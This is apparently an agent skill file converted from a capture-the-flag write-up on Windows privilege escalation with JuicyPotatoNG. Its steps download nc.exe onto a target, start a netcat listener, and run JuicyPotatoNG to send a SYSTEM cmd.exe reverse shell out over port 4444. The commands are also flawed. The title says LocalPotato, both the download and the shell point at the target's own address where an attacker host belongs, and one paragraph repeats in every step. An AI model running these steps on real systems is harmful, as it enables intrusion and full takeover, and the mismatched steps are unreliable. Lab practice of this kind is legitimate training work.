---
id: challenge-windows-privesc-with-localpotato-0cf802
name: windows privesc with localpotato
description: https://github.com/antonioCoco/JuicyPotatoNG https://github.com/ohpe/juicy-potato Before exploiting, we need to upload nc.exe (it is available from here) to the target machine. Next start a listener in local machine. Then execute JuicyPotato in target machine.
category: pwn
triggers: [windows privesc with localpotato, general, unknown, windows, privesc, localpotato]
tools: [netcat]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-a1eb7b7711af
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# windows privesc with localpotato

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-a1eb7b7711af.json` (`TECH-514568F41F5FFA99`)
**Source validation:** `imported`

## When to use

- windows privesc with localpotato
- general
- Unknown

## Steps

### 1. Payloads

https://github.com/antonioCoco/JuicyPotatoNG https://github.com/ohpe/juicy-potato Before exploiting, we need to upload nc.exe (it is available from here) to the target machine. Next start a listener in local machine. Then execute JuicyPotato in target machine.

```bash
Invoke-WebRequest -Uri http://{target_ip}:8000/nc.exe -OutFile c:\Temp\nc.exe
```

### 2. Payloads (command 2)

https://github.com/antonioCoco/JuicyPotatoNG https://github.com/ohpe/juicy-potato Before exploiting, we need to upload nc.exe (it is available from here) to the target machine. Next start a listener in local machine. Then execute JuicyPotato in target machine.

```bash
nc -lvnp 4444
```

### 3. Payloads (command 3)

https://github.com/antonioCoco/JuicyPotatoNG https://github.com/ohpe/juicy-potato Before exploiting, we need to upload nc.exe (it is available from here) to the target machine. Next start a listener in local machine. Then execute JuicyPotato in target machine.

```bash
JuicyPotatoNG.exe -t * -p "c:\Temp\nc.exe" -a "{target_ip} 4444 -e cmd.exe"
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
